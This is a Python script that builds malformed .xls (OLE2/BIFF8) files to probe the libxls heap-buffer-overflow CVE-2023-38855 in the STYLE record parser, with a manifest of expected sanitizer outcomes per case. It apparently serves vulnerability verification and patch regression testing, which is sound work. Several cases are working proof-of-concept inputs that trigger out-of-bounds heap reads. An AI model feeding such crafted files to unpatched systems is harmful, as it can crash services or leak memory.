#!/usr/bin/env python3
"""Generate minimal OLE2/BIFF8 .xls probe files for libxls.cve-2023-38855.

Each file is a Compound File Binary (CFB/OLE2) container with a single
"Workbook" stream holding three BIFF records: a BIFF8 BOF (workbook
globals), one STYLE record (id 0x0293) whose size and payload are chosen
per case, and an EOF.  The Workbook stream is padded past the 4096-byte
mini-stream cutoff so it lives in the regular FAT (512-byte sectors),
which keeps the container writer free of the mini-FAT.

The STYLE record is the record the reported heap-buffer-overflow reads in
xls_parseWorkBook (src/xls.c) when the debug printer dereferences the
payload `buf` (realloc'd to exactly the record size) past its end.  The
cases vary the record size and the built-in flag bit (0x8000 of idx) to
probe the two sibling branches of the STYLE handler:

  - idx read: reads a 2-byte unsigned short at offset 0 (needs size >= 2);
  - built-in branch (idx & 0x8000): reads ident at offset 2 and lvl at
    offset 3 (needs size >= 4);
  - user branch (idx & 0x8000 == 0): get_string(&buf[2], size-2, 1) which
    is internally bounded by its len argument.

Usage: python3 scripts/xlsstyle_make_cases.py OUTDIR
Writes the case files and a MANIFEST.tsv (name, size, builtin, payload_hex,
expected_class) into OUTDIR.  The expected_class column is this examiner's
oracle; it is NOT consulted by the program and is checked against the run
logs by scripts/check_predictions.py.
"""
import os
import struct
import sys

SECTOR = 512
ENDOFCHAIN = 0xFFFFFFFE
FREESECT = 0xFFFFFFFF
FATSECT = 0xFFFFFFFD
NOSTREAM = 0xFFFFFFFF

XLS_RECORD_BOF = 0x0809
XLS_RECORD_EOF = 0x000A
XLS_RECORD_STYLE = 0x0293


def biff(rec_id, payload):
    return struct.pack("<HH", rec_id, len(payload)) + payload


XLS_RECORD_BOUNDSHEET = 0x0085


def workbook_stream(style_size, builtin, payload):
    # BIFF8 BOF: vers=0x0600 (-> is5ver false), dt=0x0005 (globals), 12 pad.
    bof = biff(XLS_RECORD_BOF, struct.pack("<HH", 0x0600, 0x0005) + b"\x00" * 12)
    # STYLE payload: caller supplies exact bytes of length style_size.
    assert len(payload) == style_size, (len(payload), style_size)
    style = biff(XLS_RECORD_STYLE, payload)
    eof = biff(XLS_RECORD_EOF, b"")
    # One worksheet BOF (dt=0x0010) + EOF, referenced by a BOUNDSHEET so the
    # downstream xls_parseWorkSheet of the test2 harness finds a sheet and
    # does not fault on an empty sheet list (that fault is unrelated to STYLE).
    ws = biff(XLS_RECORD_BOF, struct.pack("<HH", 0x0600, 0x0010) + b"\x00" * 12) + eof
    # BOUNDSHEET payload: filepos(4) type(1) visible(1) + empty BIFF8 name.
    # filepos points at the worksheet BOF offset within the Workbook stream.
    filepos = len(bof) + len(style) + 12 + len(eof)  # 12 == len(this BOUNDSHEET record)
    boundsheet = biff(XLS_RECORD_BOUNDSHEET,
                      struct.pack("<IBB", filepos, 0, 0) + b"\x00\x00")
    assert len(boundsheet) == 12, len(boundsheet)
    stream = bof + style + boundsheet + eof + ws
    # pad past the 4096-byte cutoff so the stream uses the big FAT.
    if len(stream) < 4096 + 512:
        stream += b"\x00" * (4096 + 512 - len(stream))
    # round up to a sector multiple
    if len(stream) % SECTOR:
        stream += b"\x00" * (SECTOR - len(stream) % SECTOR)
    return stream


def dir_entry(name, obj_type, color, left, right, child, start, size):
    name16 = name.encode("utf-16-le") + b"\x00\x00"
    namelen = len(name16)
    e = name16 + b"\x00" * (64 - len(name16))
    e += struct.pack("<H", namelen)
    e += struct.pack("<B", obj_type)
    e += struct.pack("<B", color)
    e += struct.pack("<III", left & 0xFFFFFFFF, right & 0xFFFFFFFF, child & 0xFFFFFFFF)
    e += b"\x00" * 16          # CLSID
    e += struct.pack("<I", 0)  # state bits
    e += b"\x00" * 16          # create/modify time
    e += struct.pack("<I", start & 0xFFFFFFFF)
    e += struct.pack("<Q", size)
    assert len(e) == 128, len(e)
    return e


def build_cfb(stream):
    nsect_stream = len(stream) // SECTOR
    # layout: sector 0 = FAT, sector 1 = directory, sectors 2.. = stream.
    stream_start = 2
    nsect_total = 2 + nsect_stream
    # FAT array (one entry per sector), padded to a full sector of DWORDs.
    fat = [FREESECT] * (SECTOR // 4)
    fat[0] = FATSECT
    fat[1] = ENDOFCHAIN  # directory chain (1 sector)
    for i in range(nsect_stream):
        s = stream_start + i
        fat[s] = ENDOFCHAIN if i == nsect_stream - 1 else s + 1
    fat_bytes = b"".join(struct.pack("<I", x) for x in fat)

    # directory sector: Root Entry, Workbook, two empty entries.
    root = dir_entry("Root Entry", 5, 1, NOSTREAM, NOSTREAM, 1, ENDOFCHAIN, 0)
    wb = dir_entry("Workbook", 2, 1, NOSTREAM, NOSTREAM, NOSTREAM, stream_start, len(stream))
    empty = dir_entry("", 0, 0, NOSTREAM, NOSTREAM, NOSTREAM, 0, 0)
    directory = root + wb + empty + empty

    # header (512 bytes)
    h = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
    h += b"\x00" * 16                       # CLSID
    h += struct.pack("<H", 0x003E)          # minor version
    h += struct.pack("<H", 0x0003)          # major version 3
    h += struct.pack("<H", 0xFFFE)          # byte order
    h += struct.pack("<H", 0x0009)          # sector shift (512)
    h += struct.pack("<H", 0x0006)          # mini sector shift (64)
    h += b"\x00" * 6                        # reserved
    h += struct.pack("<I", 0)               # num dir sectors (v3: 0)
    h += struct.pack("<I", 1)               # num FAT sectors
    h += struct.pack("<I", 1)               # first dir sector
    h += struct.pack("<I", 0)               # transaction signature
    h += struct.pack("<I", 0x00001000)      # mini stream cutoff
    h += struct.pack("<I", ENDOFCHAIN)      # first mini FAT sector
    h += struct.pack("<I", 0)               # num mini FAT sectors
    h += struct.pack("<I", ENDOFCHAIN)      # first DIFAT sector
    h += struct.pack("<I", 0)               # num DIFAT sectors
    difat = [0] + [FREESECT] * 108          # FAT is in sector 0
    h += b"".join(struct.pack("<I", x) for x in difat)
    assert len(h) == 512, len(h)

    sectors = [fat_bytes, directory] + [stream[i * SECTOR:(i + 1) * SECTOR] for i in range(nsect_stream)]
    assert len(sectors) == nsect_total
    return h + b"".join(sectors)


def make_case(outdir, name, style_size, builtin, payload, expected):
    stream = workbook_stream(style_size, builtin, payload)
    data = build_cfb(stream)
    with open(os.path.join(outdir, name), "wb") as f:
        f.write(data)
    return (name, style_size, 1 if builtin else 0, payload.hex(), expected)


def cases():
    """Return list of (name, size, builtin, payload, expected_class).

    expected_class oracle (this examiner's model), for the test2_libxls
    debug path (xls_debug != 0), on the unpatched base:
      ASAN   -> heap-buffer-overflow sanitizer report
      OK     -> parses, no sanitizer report
    After the developer patch every reaching-undersized record is rejected
    by xls_isRecordTooSmall (LIBXLS_ERROR_PARSE) and no case is ASAN.
    """
    out = []

    def bi(idx):   # built-in idx: set 0x8000
        return idx | 0x8000

    def us(idx):   # user idx: clear 0x8000
        return idx & 0x7FFF

    # --- idx read, both flavours: needs size >= 2 ---
    # size 0: no payload. reading idx (2 bytes) overruns.
    out.append(("s0", 0, False, b"", "ASAN"))
    # size 1: 1-byte payload (the reported PoC shape). idx read overruns.
    out.append(("s1", 1, False, b"\x00", "ASAN"))

    # --- built-in branch (idx & 0x8000): needs size >= 4 ---
    # size 2: idx only, built-in -> reads ident at offset 2 (overrun).
    out.append(("bi_s2", 2, True, struct.pack("<H", bi(0x10)), "ASAN"))
    # size 3: idx + ident, built-in -> reads lvl at offset 3 (overrun).
    out.append(("bi_s3", 3, True, struct.pack("<H", bi(0x10)) + b"\x00", "ASAN"))
    # size 4: idx + ident + lvl, built-in -> fully in bounds.
    out.append(("bi_s4", 4, True, struct.pack("<H", bi(0x10)) + b"\x01\x02", "OK"))
    # size 6: built-in, extra trailing bytes -> in bounds.
    out.append(("bi_s6", 6, True, struct.pack("<H", bi(0x10)) + b"\x01\x02\x03\x04", "OK"))

    # --- user branch (idx & 0x8000 == 0): get_string(&buf[2], size-2, 1) ---
    # get_string is internally bounded by len=size-2, so no overrun for size>=2.
    # size 2: user, len=0 -> get_string returns NULL immediately. no overrun.
    out.append(("us_s2", 2, False, struct.pack("<H", us(0x10)), "OK"))
    # size 3: user, len=1, cch byte=0 -> get_string reads 2-byte len? len=1 < 2 -> NULL. no overrun.
    out.append(("us_s3", 3, False, struct.pack("<H", us(0x10)) + b"\x00", "OK"))
    # size 4: user, name-length word=0 -> empty name, in bounds.
    out.append(("us_s4", 4, False, struct.pack("<H", us(0x10)) + b"\x00\x00", "OK"))
    # size 7: user, claims a short name that fits -> in bounds.
    # idx(2) + len-word 0x0002 + flag byte 0 (non-unicode) + 2 name bytes.
    out.append(("us_s7", 7, False, struct.pack("<H", us(0x10)) + b"\x02\x00\x00AB", "OK"))
    # size 6: user, name-length word claims 100 (truncated); get_string
    # bounds-check returns NULL -> no overrun on base; patch rejects (3+ident).
    out.append(("us_trunc", 6, False, struct.pack("<H", us(0x10)) + b"\x64\x00\x00\x00", "OK"))

    return out


def main():
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(2)
    outdir = sys.argv[1]
    os.makedirs(outdir, exist_ok=True)
    rows = []
    for (name, size, builtin, payload, expected) in cases():
        rows.append(make_case(outdir, name, size, builtin, payload, expected))
    with open(os.path.join(outdir, "MANIFEST.tsv"), "w") as f:
        f.write("name\tsize\tbuiltin\tpayload_hex\texpected_base\n")
        for r in rows:
            f.write("\t".join(str(x) for x in r) + "\n")
    print("wrote %d cases to %s" % (len(rows), outdir))


if __name__ == "__main__":
    main()
